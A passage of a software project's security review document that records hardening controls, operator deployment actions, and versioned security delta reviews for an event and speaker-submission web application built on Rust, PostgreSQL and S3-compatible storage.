| Headers / proxy (11.7, 11.14) | HSTS from the proxy only (`max-age=15552000; includeSubDomains`); strict CSP (`script-src 'self'`, `connect-src 'self' <STORAGE_PUBLIC_ORIGIN>`, `object-src 'none'`, `frame-ancestors 'none'`); `Referrer-Policy: no-referrer`; `X-Frame-Options: DENY`; `Cache-Control: no-store` on `/api/*`; `Server: nginx` with no version; TLS 1.2/1.3 Mozilla intermediate ciphers (`SEC-11` fixed) | `config/production.yaml`, `deploy/nginx/nginx.conf.template`, `deploy/nginx/api-headers.conf`, `src/transport.rs::tests::production_secure_headers_are_strict` |
| Edge rate limits (11.10) | `/api/v1/auth/` and `/api/v1/me/password` (`SEC-02` proxy fix) 10 r/min burst 5; rest 300 r/min burst 50; keyed on `$binary_remote_addr`; client `X-Forwarded-For` overwritten | `deploy/nginx/nginx.conf.template`; WS-A/WS-D probes |
| Transport guard (11.14) | Production refuses to boot without `sslmode=require|verify-*`, with `MAILER_TLS=none`, or with non-`https://` `STORAGE_ENDPOINT` unless `ALLOW_INSECURE_LOCAL_TRANSPORT=true` is set | `src/transport.rs` with unit tests |
| Secrets (11.12) | No secret in git (`.env*`, keys, dumps ignored); production config has no default for any secret; compose uses `:?` for each; `src/settings.rs::enforce_production` checks `JWT_SECRET` (>= 64 decoded bytes), `UNSUBSCRIBE_TOKEN_SECRET` (>= 32 chars), `FRONTEND_URL` (`https://`), `STORAGE_*`, and `STORAGE_PUBLIC_ORIGIN` (`https://` origin without path); `.dockerignore` excludes `.env*`, `deploy/`, `tests/`, `.git/` | `.gitignore`, `Dockerfile`, `deploy/docker-compose.prod.yml`, `src/settings.rs` |
| DB least privilege (11.15, V7) | `app_runtime` DML only (`REVOKE DELETE` on `users`, `speaker_applications`, `event_participations`, `speaker_submissions`, `speaker_submission_files`; frozen v1.2 tables `speaker_applications`, `speaker_profiles` have `REVOKE INSERT, UPDATE, DELETE`; read-only `seaql_migrations`); `app_queue` confined to schema `loco_queue`; Postgres `pg_hba.conf` rejects non-TLS & TCP superuser logins (`SEC-10`); no superuser roles; `PUBLIC` without CREATE | `deploy/postgres/roles.sql`, `deploy/postgres/harden.sql`, `deploy/postgres/20-pg-hba.sh` |
| App containers | `api`/`worker`/`migrate`: uid 10001, `read_only`, `cap_drop: ALL`, `no-new-privileges`, `mem_limit`/`pids_limit`, separated `edge`/`backend` networks (`SEC-08`/`SEC-09`), digest-pinned base images, no published DB/app ports | `Dockerfile`, `deploy/docker-compose.prod.yml` |
| Secure config (11.17) | JSON logs, `pretty_backtrace: false`, `enable_logging: false`, no auto-migrate/truncate/recreate/flush, `mailer.stub` absent, `static` SPA enabled with `fallback` disabled, scheduler once in `worker` | `config/production.yaml`; `src/transport.rs::tests::production_yaml_enforces_json_logging_and_safe_flags` |
| Dependencies (11.16, V25) | `cargo audit` (526 crates incl. OpenDAL/`storage_aws_s3` against 1,509 advisories): 0 vulnerabilities, 1 allowed unmaintained warning (`RUSTSEC-2024-0449` `unsafe-libyaml 0.2.11`, transitive via `loco-rs 1.3.1`, listed in `deny.toml`); `cargo deny check`: `advisories ok, bans ok, licenses ok, sources ok`; `Cargo.lock` committed; builds `--locked` | Verified 2026-11-15 (`cargo audit`, `cargo deny check`) |

## Operator actions (cannot be fixed in the repo)

1. **TLS certificate:** mount a real certificate and key (or ACME) into `proxy`. Decide on HSTS `preload` only after the domain is stable.
2. **Docker daemon and VM network (SEC-04):**
   - Prefer `"userland-proxy": false`, and keep `iptables`/`ip6tables` enabled, or give the compose network IPv6.
   - From two external hosts, over IPv4 and IPv6, confirm that the access log shows the real addresses, that `/_ping` returns 403, and that the 429 buckets are separate.
   - Behind a load balancer, add `set_real_ip_from`.
3. **VM firewall:** open only 80/443 (and SSH from an admin range). Postgres, Mailpit and the api port must never be reachable from outside.
4. **Secrets:** generate with `openssl rand -base64 64` (JWT) and `-hex 32` or more (unsubscribe, DB passwords). Inject them from a secret manager rather than a long-lived env file on disk, and restrict the `docker` group (it can read env through `docker inspect`). Never set `ALLOW_INSECURE_LOCAL_TRANSPORT` in production.
5. **Mail:**
   - Move SES out of the sandbox and choose the region and quota (Q16).
   - Publish SPF, DKIM and DMARC records for `MAIL_DOMAIN`.
   - Add one-click `List-Unsubscribe` (Q15) before bulk sending.
   - Watch bounce and complaint rates (relevant to SEC-03 abuse; SEC-12 per-speaker publish quota is superseded by Admin-only publishing in v1.3).
6. **Managed Postgres (if used):** `sslmode=verify-full` with the provider CA, private networking only, automated backups with PITR, encryption at rest.
7. **Logs:** treat application logs as PII (user pids, etc.). Restrict access, set retention, and make the pipeline tolerate non-JSON lines.
8. **Alerting:** alert on bursts of 5xx/`server_panic`, on 429 rates, on sustained `invalid_credentials`, and on `storage_probe_failed` / `StoragePermissionDenied` (`503`). Watch for registration spikes (CAPTCHA is deferred, Q17).
9. **Capacity:** re-measure Argon2 timing and run the k6 suite on the target VM (`docs/load-test-report.md`). Size `mem_limit` from the results (SEC-08).
10. **Bootstrap:** create the first admin with `task create_admin` out of band. Rotate the local stack's throwaway secrets if `deploy/.env.prod.local` is ever copied to a server.
11. **Object Storage (v1.3):** configure private bucket ACLs / Block Public Access, bucket versioning/replication >= 14 days (design 14.7), scoped IAM policy + `s3:ListBucket` matching `missing_object_reported_as_not_found`, and strict bucket CORS allowing `PUT` only from the exact `FRONTEND_URL` `https://` origin (`docs/runbooks/go-live-checklist.md` §7).

---

## v1.3 + P6-R Security Delta Review (2026-11-15; re-synced post-remediation)

> *Update (2026-11-15, working tree atop `ce151f1`):* Following Phase 6 / v1.3 remediation on `main`, design-review & backlog items `F01/V31–32`, `F04/V36–37`, `F05/V38–39`, `F06/V41`, `F07/V42`, `F08/V43–44`, `F10/V49`, `F11/V51`, and `V52` (`API-49` last-active-Admin protection) were implemented and locally verified against PostgreSQL 17, MinIO, and host/mock-compose harnesses. See **Section 7 (Post-`ce151f1` Remediation Verification)** below. Remaining external/open items: AWS S3 live verification (`V27`, `V28` AWS leg, `V35` AWS leg), release-mode Argon2 timing (`V11`), live multi-container Compose cutover transcript (`V51`), DB audit decision (`Q51`/`V53`), `Q47–Q50`/`Q39`, and `ADR-022`/`Q44`/`V26` (`Risk Acceptance Proposed`).

| Item | Value |
|---|---|
| Scope | Domain transition v1.3 (M1–M5), same-origin Vite + React SPA (`ADR-024`), private S3/MinIO presentation file upload/download pipeline (`ADR-021`, `ADR-022`), P6-R deployment alignment, and post-`ce151f1` remediation (`V27–V52`) |
| Baselines | `docs/SYSTEM_DESIGN.md` (§7.10, §11.1–11.18, §13.4, §16.5, §17, §18.2–18.4) and historical WS-D review (`df4b2e0`) |
| Verdict scope | Covers both `SEC-xx` P6-R controls and the post-`ce151f1` code/policy/concurrency fixes (`V27–V52`); excludes live AWS S3 (`V27`/`V28`/`V35`), release `V11`, live Compose cutover transcript (`V51`), and unresolved product/risk-acceptance decisions (`Q47–Q51`, `Q39`, `Q44`/`ADR-022`/`V26`) |
| Delta Verdict | **0 HIGH, 0 open MEDIUM code/policy findings** on local PG-17/MinIO verification; **Phase 6 Acceptance = Pending** until external AWS S3 (`V27`/`V28`), live Compose cutover (`V51`), release `V11`, and `Q47–Q51`/`Q44` are signed off (`ADR-022` / `V26` remain `Risk Acceptance Proposed`) |

### 1. New Database Entities & Least-Privilege Grants (`deploy/postgres/harden.sql`)

- **Schema changes:**
  - `event_participations` (M1 `m20261301_000001_event_participations.rs`): replaces `event_registrations` in place with `participation_type` (`'attendee' | 'speaker'`), partial unique index `uq_event_participations_active` ensuring at most one active participation per `(event_id, user_id)`, and composite unique key `uq_event_participations_id_type` `(id, participation_type)`.
  - `speaker_submissions` (M1): references `event_participations(id, participation_type)` via composite FK `fk_speaker_submissions_participation` (`ON DELETE RESTRICT`) and `reviewed_by -> users(id)` (`ON DELETE RESTRICT`).
  - `speaker_submission_files` (M4 `m20261304_000001_speaker_submission_files.rs`): stores slide metadata (`pid`, `submission_id`, `uploaded_by`, `object_key`, `file_kind`, `content_type`, `declared_size_bytes`, `size_bytes`, `status`, `upload_expires_at`, `completed_at`, `ended_at`, `rejection_reason`, `object_deleted_at`), `CHECK` constraints (`pdf`/`pptx` MIME binding, status/timestamp state invariants, size bounds), and partial unique indexes `uq_speaker_submission_files_one_active` and `uq_speaker_submission_files_one_pending`.
  - `m20261305_000001_contract_legacy_speaker.rs` (M5): enforces the pre-contraction data verification gate (`RAISE EXCEPTION` if any non-draft event with `speaker_id IS NOT NULL` lacks a valid `speaker` or registered `attendee` participation); physical `DROP` of `events.speaker_id` and frozen v1.2 tables remains gated on Q39 / export checksums per §16.3.3.
- **Least-privilege DB grants (`deploy/postgres/harden.sql`, `roles.sql`):**
  - `app_runtime` remains DML-only (`no DDL`, `seaql_migrations` read-only), and `REVOKE DELETE` protects `users`, `speaker_applications`, `event_participations`, `speaker_submissions`, and `speaker_submission_files` from runtime deletion.
  - M3 freeze explicitly locks legacy v1.2 tables (`REVOKE INSERT, UPDATE, DELETE ON speaker_applications, speaker_profiles FROM app_runtime`).
  - `app_queue` stays isolated in schema `loco_queue` (V7).

### 2. Authorization & BOLA Enforcement on Submissions and Slide Files

- **Admin-only event lifecycle:** Event creation, updates, draft deletion, publish, cancel, and attendee lists live exclusively under `/api/v1/admin/events*` (`src/controllers/admin_events.rs`) protected by `RequireAdmin` and re-verified inside `src/services/events.rs` via `policies::can_manage_events(role, status)`.
- **Owner-only self-service vs. admin access (`src/controllers/speaker_submissions.rs`, `src/controllers/admin_speaker_submissions.rs`):**
  - Author routes (`/api/v1/events/{event_id}/speaker-submissions`, `/api/v1/me/speaker-submissions*`, and compatibility aliases under `/api/v1/speaker-submissions/{id}/files*`) authenticate with `CurrentUser` and verify row ownership (`part.user_id == actor.id`) inside `src/services/speaker_submissions.rs` and `src/services/submission_files.rs` on locked rows in global lock order (`events -> event_participations -> speaker_submissions -> speaker_submission_files -> users`).
  - Non-owners accessing `/api/v1/me/speaker-submissions/{id}` or `/files/*` receive `404 not_found` (`AppError::NotFound`) so foreign submission/file existence is never leaked (`test_f18_03_non_owner_non_admin_forbidden`).
  - Mutations on files (`init_upload`, `complete_upload`, `delete_file`) re-check `policies::can_manage_own_submission_files(actor, part.user_id, &part.status, event_status, now_utc, materials_deadline)` on the locked rows (requiring active account, owner match, submission `pending` or `approved`, event `published`, and `now < materials_deadline`).
  - Presigned download URL issuance is split cleanly between `GET /api/v1/me/speaker-submissions/{id}/files/{file_id}/download-url` (`presign_download_for_author`) and `GET /api/v1/admin/speaker-submissions/{id}/files/{file_id}/download-url` (`presign_download_for_admin`, `RequireAdmin`), both enforcing `policies::can_download_submission_file` (active owner or active admin, matching `submission_id`, `file.status == "active"`) and setting `Cache-Control: no-store`.

### 3. Co-Admin Self-Review Prevention (`cannot review own submission`)

- **Rule & enforcement:** Admins are permitted to submit speaker proposals for events (Q41), but cannot approve or reject their own submission.
- **Policy & service check:** `policies::can_review_submission(actor, applicant_id)` (`src/authz/policies.rs`) requires `actor.role == Role::Admin && actor.id != applicant_id`. Inside `src/services/speaker_submissions.rs` (`admin_approve` and `admin_reject`), after acquiring locks in canonical order including `users FOR SHARE`, `if admin.id == part.user_id { return Err(AppError::Forbidden); }` executes **before** status or idempotency branches, returning HTTP `403 forbidden`.
- **Verification:** Covered by `test_f13_05_admin_cannot_self_review` (`tests_e2e/tier1_features/f08_to_f14_domain_auth.rs`), `test_b13_01_admin_self_review_approval_fails_403`, and `test_b13_02_admin_self_review_rejection_fails_403` (`tests_e2e/tier2_boundaries/b08_to_b14_domain_auth.rs`). Can additionally be audited at DB level by checking `speaker_submissions s JOIN event_participations p ON p.id = s.participation_id WHERE s.reviewed_by = p.user_id`.

### 4. Privacy of `notes_to_admin`, `review_note`, and Applicant Email

- **Public event program (`GET /api/v1/events/{event_id}/program`, API-16):**
  - Renders `PublicProgramItemView` and `PublicProgramSpeakerView` (`src/views/speaker_submissions.rs:296-314`), returning only `submission_id`, `topic_title`, `topic_description`, `tags`, `estimated_duration_minutes`, and `speaker { id, name, bio }` for `approved` submissions on non-draft events (`is_public_program_entry`).
  - Explicitly omits applicant `email`, `notes_to_admin`, `review_note`, and presentation file metadata or download links (`test_f14_04_program_hides_private_notes_and_applicant_email`), and returns `404` for `draft` events (`test_f14_05_program_404_for_draft_events`).
  - `notes_to_admin` is visible only to the submission owner (`SpeakerSubmissionView`) and admins (`AdminSpeakerSubmissionView`); `review_note` is private to the owner and admins.

### 5. Presigned S3/MinIO Upload/Download Security & Residual Risk (ADR-022)

- **Short TTLs & cache control:** `config/production.yaml` and `src/settings.rs::SubmissionFilesSettings` enforce `upload_url_ttl_seconds = 600` (bounded 60–3600) and `download_url_ttl_seconds = 300` (bounded 30–900). Both owner and admin `download-url` controller responses explicitly emit `Cache-Control: no-store`.
- **No presigned URLs in logs:** `src/services/submission_files.rs` logs only structured IDs/metadata (`file_pid`, `submission_pid`, `user_pid`, `file_kind`, `declared_size_bytes`, `admin_route`); signed query strings (`X-Amz-Signature`, `X-Amz-Credential`) never appear in application logs.
- **Metadata & content validation:**
  - Filenames pass `clean_filename_segment` + `truncate_filename_preserving_ext` (strips directories/backslashes, rejects NUL and control characters, removes Unicode bidi overrides, caps at 255 chars).
  - Strict allowlist (`pdf` -> `application/pdf`, `pptx` -> `application/vnd.openxmlformats-officedocument.presentationml.presentation`) enforced at `init_upload` (DB `CHECK` also locks `file_kind` ↔ `content_type`) and bound into `PresignPutOptions { content_type }` on the signed `PUT`.
  - Declared size bounded `1..=max_size_bytes` (`26_214_400` bytes / 25 MiB in `config/production.yaml`, capped at `MAX_DECLARED_SIZE_BYTES`).
  - Per-`(user, event)` DB-backed upload init quota (`count_inits_since_for_user_event` + `acquire_user_event_upload_quota_lock`, `max_upload_inits_per_hour = 5` -> `409 upload_limit_reached`), preventing presigned-PUT churn and orphan-object spam across withdrawals/resubmissions (`V31`, `V32`).
  - `complete_upload` executes storage I/O strictly **outside** DB transactions: calls `ctx.storage.stat()` to verify exact `actual_size_u64 == declared_size_bytes <= max_size_bytes`, then calls `read_magic_prefix(stream, 5)` over `ctx.storage.download_stream()` to read only the first 5 bytes (`read_magic_prefix_reads_only_first_bytes_from_stream`) and confirm `%PDF-` or `PK\x03\x04` before promoting the row to `active`.
  - Storage permission errors (`AccessDenied` / HTTP 403) map to `503 service_unavailable` with `Retry-After: 5` (`AppError::StoragePermissionDenied`) and are monitored by `submission_file_cleanup`'s `probe_storage` task.
- **Residual Risk 1 — Malware scanning deferred in MVP (Q44, ADR-022):**
  - **Risk Acceptance Proposed, pending risk-owner confirmation (not yet Risk Accepted; LOW/INFO under current threat boundaries):** No synchronous antivirus/ClamAV `scanning` stage exists between `pending` and `active` in MVP. A maliciously crafted `.pdf` or `.pptx` with valid magic bytes and matching declared size will be accepted.
  - **Compensating controls:** (1) Private bucket ACLs (never publicly readable); (2) strictly authenticated downloads restricted to the uploading owner and Admin reviewers via 300s presigned GET URLs (`download-url`); (3) downloads are served from an isolated `STORAGE_PUBLIC_ORIGIN` domain with zero access to the SPA's `sessionStorage` JWT or cookies (ADR-021, V20); (4) `ended_file_retention_days = 30` purges files from rejected/withdrawn submissions and cancelled events.
  - **Upgrade trigger:** If Q37 changes to allow public downloads of approved slides, synchronous malware scanning (ClamAV/serverless scan + `scanning` state) becomes mandatory before go-live.
- **Residual Risk 2 — Post-complete overwrite within PUT TTL (R2 / RR2, V26):**
  - *(Historical 2026-11-15 baseline — **Closed in code in Wave 2 `v1.11` (2026-11-18)**; see **v1.11 Wave 2 Security & Gate Closure Delta Review** below.)* Prior to `v1.11`, `speaker_submission_files` schema did not store an `etag` column, and `presign_download_inner` did not re-`stat` the object to match `etag` at download time. In `v1.11`, `speaker_submission_files.etag` is persisted under a pre/post `stat_object` TOCTOU fence during `complete_upload` (`API-27`) and re-verified (`etag` + `size_bytes` -> `409 file_integrity_mismatch`) before issuing any presigned GET URL (`API-29`, `API-42`, `API-75`), eliminating `R2` / `RR2` in code without relying on risk acceptance.

### 6. Same-Origin SPA (`ADR-024`), CSP, Bucket CORS & Re-evaluation of WS-D Findings

- **Same-origin SPA & JSON 404 guarantee (`ADR-024`, V21):** `config/production.yaml` enables `server.middlewares.static` (`frontend/dist`, fallback `frontend/dist/index.html`), sets `server.middlewares.fallback.enable: false` (enforced at boot by `src/settings.rs::enforce_production`), and wires `api_fallback_routes()` (`/api`, `/api/{*rest}` -> `AppError::NotFound`) in `src/app.rs` so unknown `/api/*` paths always return standardized JSON `404` instead of SPA HTML.
- **Strict CSP & bucket CORS (`SEC-01` resolved):** `config/production.yaml` enforces `Content-Security-Policy: default-src 'self'; script-src 'self'; connect-src 'self' <%= get_env(name="STORAGE_PUBLIC_ORIGIN") %>; img-src 'self' data:; style-src 'self'; font-src 'self'; object-src 'none'; base-uri 'none'; form-action 'self'; frame-ancestors 'none'`, `Referrer-Policy: no-referrer`, `X-Frame-Options: DENY`, `Cross-Origin-Opener-Policy: same-origin` (verified by `src/transport.rs::tests::production_secure_headers_are_strict`), and `settings::enforce_production` requires `STORAGE_PUBLIC_ORIGIN` to be a pathless `https://` origin. Bucket CORS allows direct `PUT` only from `FRONTEND_URL`.
- **Re-evaluation of prior WS-D findings (`df4b2e0` -> `main` 2026-11-15):**
  - **`SEC-12` (LOW: publish fan-out had no per-speaker quota) -> Superseded / No Longer Applicable:** In v1.2, approved global speakers could create and publish events at will, triggering site-wide notification fan-out. Under v1.3 (`M2`), `can_manage_events` restricts event creation and publishing exclusively to Admins (`RequireAdmin`). Non-admin users can no longer publish events or initiate notification fan-out.
  - **`SEC-14` (INFO: disallowed-origin CORS preflight returned 200 without ACAO) -> Superseded / No Longer Applicable:** Under v1.3 + `ADR-024`, the SPA and API are same-origin and API CORS middleware is removed from `config/production.yaml` (`src/settings.rs::enforce_production` refuses to boot if `server.middlewares.cors.enable` is `true`). `OPTIONS` preflight checks no longer invoke API CORS headers; the only cross-origin preflight is the direct S3/MinIO bucket upload controlled by bucket CORS. *(Operational hygiene note: `deploy/docker-compose.prod.yml:33` and `deploy/.env.prod.example:32` still retain unused `FRONTEND_ORIGIN` variable declarations; these should be removed from compose templates when convenient, as `config/production.yaml` ignores `FRONTEND_ORIGIN` and `docs/runbooks/go-live-checklist.md` §1 no longer requires it.)*
  - **Status summary of WS-D findings (`SEC-01`..`SEC-11`, `SEC-13`):**
    - Resolved in repo & verified: `SEC-01` (strict CSP/Referrer/XFO/COOP + `Cache-Control: no-store`), `SEC-02` (`/api/v1/me/password` lockout + nginx `auth` zone), `SEC-03` (control-char/NUL stripping via `valid_json.rs`), `SEC-05` (`MAX_PAGE = 1_000_000` in `listing.rs`), `SEC-07` (`settings::enforce_production` secret/URL/storage boot checks), `SEC-08` (`argon2_semaphore()` + compose `mem_limit`/`pids_limit`), `SEC-09` (`edge`/`backend` network split + hardened `proxy`/`postgres` caps), `SEC-10` (`deploy/postgres/20-pg-hba.sh` TLS-only & no TCP superuser), `SEC-11` (Mozilla intermediate TLS ciphers in `nginx.conf.template`).
    - Operator / backlog items carried forward: `SEC-04` (VM daemon `userland-proxy: false` / IPv6 check at deploy), `SEC-06` (`SafeRequestLog` hygiene / log access & retention; verify `logger` middleware setting in prod), `SEC-13` (CI third-party action SHA pinning & Trivy container scan backlog), and `SEC-15`..`SEC-21` (informational operator hygiene).

### 7. Post-`ce151f1` Remediation Verification (2026-11-15)

1. **`API-49` / `V52` (Last-active-Admin invariant & deadlock freedom):** `src/services/admin_users.rs` (`change_role`, `suspend`, `reactivate` via `lock_actor_and_target_for_update` + ascending-`id` `FOR UPDATE` over active Admins) and `src/authz/policies.rs` (`can_demote_active_admin`) reject demoting the last active Admin with `AppError::LastAdminProtected` (`409 last_admin_protected`, `src/errors.rs`); `src/services/events.rs` (`lock_actor_and_optional_speaker_for_share`) acquires `users` locks in ascending `id` order to eliminate ABBA deadlocks against admin role changes. Verified by `tc_role_07..09` (`tests/requests/admin_users.rs`), `role_concurrency::*` (`6/6`, `tests/services/role_concurrency.rs`), and `suspend_and_reactivate_racing_demote_never_deadlock_or_bypass_authz`. *(DB audit logging `V53` remains open under `Q51`.)*
2. **Owner-only `/me/*` policy & BOLA boundaries (`V43`, `V44`):** Dead owner-or-Admin policy helpers (`can_view_participation`, `can_view_registration`) were removed and replaced by owner-only `can_view_own_participation` (`src/authz/policies.rs`). Verified by `tc_az_04_and_tc_az_10_submissions_me_routes_are_owner_only_even_for_admin` (`tests/requests/speaker_submissions.rs`), `tc_az_10_admin_on_me_registrations_gets_404_while_admin_attendee_route_returns_200` (`tests/requests/registrations_read.rs`), and `minio_admin_me_download_blocked_and_mixed_ids_return_404` (`tests/requests/submission_files.rs`).
3. **Upload quota, capability TTL, OpenDAL error classification & retention (`V27`, `V28`, `V31`, `V32`, `V34`, `V35`, `V36`, `V37`, `V38`):** `src/models/speaker_submission_files.rs` implements `count_inits_since_for_user_event`, `acquire_user_event_upload_quota_lock` (`pg_advisory_xact_lock`), grace-aware `claim_purge_batch`, and `completed`+`pending` `soft_delete_expired_retention`; `src/services/submission_files.rs` adds `SubmissionStorage::RawS3` bypassing OpenDAL `RetryLayer` (`build_raw_s3_operator`), preserves `NotFound`/`PermissionDenied`/transient semantics in `classify_opendal_error`, and computes remaining PUT TTL via `compute_remaining_upload_presign_ttl`. Local MinIO tests (incl. STS Policy B without `s3:ListBucket` and `Barrier` concurrency races) and unit retry-layer tests passed with 0 failures; live AWS S3 verification (`V27`, `V28` AWS leg, `V35` AWS leg) remains **Pending**.
4. **Auth timing, queue least-privilege & cutover safety (`V41`, `V42`, `V49`, `V51`):** `tests/services/auth_timing.rs` (`2/2`) verifies single Argon2 execution outside DB transactions and `503` saturation across branches (release benchmark `V11` remains `#[ignore]`); `tests/queue/db_roles.rs` (`2/2`) verifies PostgreSQL 17 `app_queue`/`loco_queue` vs `app_runtime`/`public` isolation; `deploy/m5_gate.sh` + `deploy/release.sh --maintenance` passed `deploy/rehearsals/test_m5_gate_and_release.sh` against PostgreSQL 17 with stubbed `docker compose` CLI (live multi-container Compose cutover transcript `V51` remains **Pending**).
5. **Unchanged risk-acceptance posture (`V26`, `ADR-022`, `Q44`):** Both post-`complete` PUT-window overwrite risk (`V26` / `R2` / `RR2`, no `etag` check) and deferred MVP malware scanning (`ADR-022` / `Q44`) remain **Risk Acceptance Proposed**, pending formal risk-owner sign-off.

---

## v1.4 Security Delta Review (Approval-Based Attendee Registration)

> *Scope (`R1–R5`):* Converts attendee registration (`POST /api/v1/events/{event_id}/registrations`, `API-17`) from immediate `'registered'` confirmation to admin-reviewed applications (`attendee_applications`, `status = 'pending' -> 'registered' | 'rejected' | 'cancelled'`) with Admin queue/review endpoints (`API-50..53`) and single-recipient transactional emails (`attendee_application.received`, `attendee_application.reviewed`).

| Control | v1.4 Threat & Mitigation | Verification Target |
|---|---|---|
| Schema & Least Privilege (`harden.sql`, `V54`, `TC-MIG-12`) | `attendee_applications` enforces 1:1 attendee binding via composite FK `fk_attendee_applications_participation (participation_id, participation_type)` (`ck_attendee_applications_type = 'attendee'`), `ON DELETE RESTRICT`, reason/review length `CHECK`s, and `m20261401` additive cutover; `deploy/postgres/harden.sql` revokes `DELETE` from `app_runtime` on `attendee_applications` alongside `event_participations` | `tests/models/attendee_applications.rs` (`TC-APP-25`), `tests/queue/db_roles.rs`, `tests/migration/tc_mig.rs` (`TC-MIG-10..12`) |
| BOLA & Non-Leakage Across Roles (`TC-APP-17`, `TC-APP-18`) | `/api/v1/me/registrations/*` remains strictly owner-only (`can_view_own_participation`: non-owners and even Admins receive `404 not_found`). Admin queue/review endpoints (`API-50..53`) require `RequireAdmin` and return `404` on `speaker` PIDs so speaker submission existence/identities cannot be probed through attendee APIs | `tests/requests/{registrations_read,admin_registrations}.rs`, `tests/security/registrations.rs` |
| Co-Admin Self-Review Prevention (`TC-APP-17`) | Admins may apply as attendees, but `can_review_attendee_application(actor, applicant_id)` runs inside the locked transaction **before** status and idempotency branches, returning `403 forbidden` if `actor.id == applicant_id` (even on already-approved rows) | `src/authz/policies.rs`, `tests/requests/admin_registrations.rs`, `tests_e2e` (`test_s15`) |
| `reason`, `review_note` & Queue Count Privacy (`TC-APP-18`) | Free-text `reason` and `review_note` are normalized with `multi_line` (NUL rejected as `contains_nul`, control characters stripped except `\n`, trimmed), never echoed in validation errors or logs, and **omitted** from public `EventView`/`EventSummaryView` (`API-14`/`15`), public `/program` (`API-16`), and `outbox_events` / email bodies. `pending_application_count` is exposed exclusively on Admin views (`API-30..35`, `API-36 summary`, `API-44`) to avoid demand disclosure on public pages | `tests/security/registrations.rs`, `tests/requests/{events_read,registrations_read}.rs`, `tests_e2e` (`test_s15`) |
| `online_url` Strict Access Gate (`TC-APP-18`) | `can_view_online_url` admits **only** Admin managers (`can_manage_events`), confirmed `(attendee, registered)`, and `(speaker, approved)`; `pending`, `rejected`, and `cancelled` attendees receive `online_url: null`. Transactional emails never include `online_url` | `src/authz/policies.rs`, `tests/requests/registrations_read.rs`, `tests_e2e` (`test_s15`), `tests/workers/email_notification.rs` |
| Outbox & Transactional Email Privacy (`TC-NOTI-13`) | `m20261402` restricts `outbox_events.payload` to minimal identifiers (`{ "application_id", "decision" }` — zero PII, zero `reason`/`review_note`), templates escape user/event values via `\| escape_html`, CR/LF is stripped from subjects, and pending emails are `skipped` (`application_status_changed`) if withdrawn/cancelled prior to dispatch | `tests/workers/{outbox,email_notification}.rs`, `src/mailers/event_notifications.rs` |
| Stop-then-Migrate Cutover Gate (`V56`) | `m20261401_000001_attendee_applications` is enforced as non-backward-compatible in `deploy/release.sh` (`pending_non_compat`), requiring `--maintenance` (stop `api`/`worker` -> verify zero `pg_stat_activity` app sessions -> verified `pg_dump` -> migrate -> `harden.sql`) so no v1.3 binary can insert unapproved `'registered'` rows post-migration | `deploy/release.sh`, `deploy/smoke.sh`, `deploy/rehearsals/test_m5_gate_and_release.sh` |

---

## v1.5 & v1.6 Security Delta Review (Email Ownership Separation & Configurable Global Policies)

> *Scope:* Records the security posture of v1.5 (`e33797f`, separating `email_verified_at` account verification from `email_ownership_verified_at` mailbox proof with `API-57..59` and `account_verification_audits`) and v1.6 (`design 7.15`, `6.16`, `8.20`, `11.20`: making password-reset and event-email ownership enforcement globally configurable by active Admins, both defaulting to `true`). **v1.6 verification status: Implemented & Locally Verified** (clean MSVC local environment with PostgreSQL 18.3, Mailpit, and local MinIO: `cargo fmt --all -- --check` passed; `cargo clippy --all-targets -- -D warnings` passed; `cargo test -- --test-threads=1` passed — `src\lib.rs` 172 passed / 0 failed / 1 pre-existing ignored `services::identity::tests::argon2id_release_timing`, `src\bin\main.rs` 2/2 passed, `tests_e2e\main.rs` 313/313 passed, `tests\mod.rs` 528/528 passed incl. `tc_v16_mig_01`, `models::email_ownership_policies`, `requests::email_ownership_policies`, `workers::auth_email`, `workers::outbox`, `workers::email_notification`, and all 15 queries in `deploy/monitoring/queries.sql`; `frontend/` `npm test` (`vitest run`) 11 files 83/83 passed incl. `AdminSettingsV16.test.tsx` 11/11, `npm run lint` 0 errors/warnings, `npx tsc --noEmit` passed, `npm run build` passed). Baseline Phase 6 external gates (`V27`/`V28`/`V35` live AWS S3, `V11` release Argon2, `V51` live multi-container Compose cutover, and open governance/risk decisions) remain distinct and unchanged.

### 1. Security Controls Preserved & Added in v1.6

| Control | v1.5 / v1.6 Security Guarantee | Reference |
|---|---|---|
| Two-Proof Separation Preserved (`7.14`, `7.15`) | Disabling either policy removes **only** the ownership prerequisite (`email_ownership_verified_at IS NOT NULL`); it **never** fabricates `email_ownership_verified_at`, `account_verification_method`, or `account_verification_audits`. `admin_manual` verification still never proves mailbox ownership, and existing assisted-recovery (`admin_manual`) capabilities are not expanded. | `docs/SYSTEM_DESIGN.md` §7.14, §7.15 |
| Fail-Closed Persistence & Fallback (`6.16`, `7.15`) | Policies live in singleton `email_ownership_policies` (`id = 1`, `CHECK (id = 1)`) shared across API and worker instances with no mutable process-local cache. Missing row `id = 1` falls back to `(true, true)`. Any DB error in `load_effective_policy` propagates and **fails closed** (never silently falls back to `false`). | `docs/SYSTEM_DESIGN.md` §5.10, §6.16, §7.15 |
| Admin Authorization & Append-Only Audit (`API-62`, `API-63`) | `PATCH /api/v1/admin/settings/email-ownership` (`API-63`) requires `RequireAdmin` plus transaction-time `FOR UPDATE` re-checks on the actor `users` row (`role = 'admin'`, `status = 'active'`, `email_verified_at IS NOT NULL`, `token_version == JWT.tv`) before lazily inserting (`INSERT ... ON CONFLICT (id) DO NOTHING`) and locking `email_ownership_policies`. Strict boolean JSON (`deny_unknown_fields`, non-boolean/unknown fields -> `400 invalid_request`; empty `{}` -> `400 validation_failed` with `errors.body[0].code = "at_least_one_setting_required"`). Only actual value transitions (`CHECK (old_value IS DISTINCT FROM new_value)`) insert append-only `email_ownership_policy_audits` rows (`REVOKE DELETE` on `email_ownership_policies` and `REVOKE UPDATE, DELETE` on `email_ownership_policy_audits` in `deploy/postgres/harden.sql`). | `docs/SYSTEM_DESIGN.md` §6.16, §8.20; `deploy/postgres/harden.sql` |
| Minimum Gates When OFF (`7.7`, `7.15`, `10.17`) | Even when `require_email_ownership_for_password_reset = false`, forgot/issue/sweep/reset still require `status = 'active'` and `email_verified_at IS NOT NULL`, and `reset_password` **never** sets `email_verified_at` or `email_ownership_verified_at`. Even when `require_email_ownership_for_event_emails = false`, fan-out and `SendEmailNotificationWorker` still enforce `status = 'active'`, `email_verified_at IS NOT NULL`, `event.status = 'published'`, `notification_preferences` opt-in (`event_published`), and application state invariants. | `docs/SYSTEM_DESIGN.md` §7.7, §7.15, §10.17 |
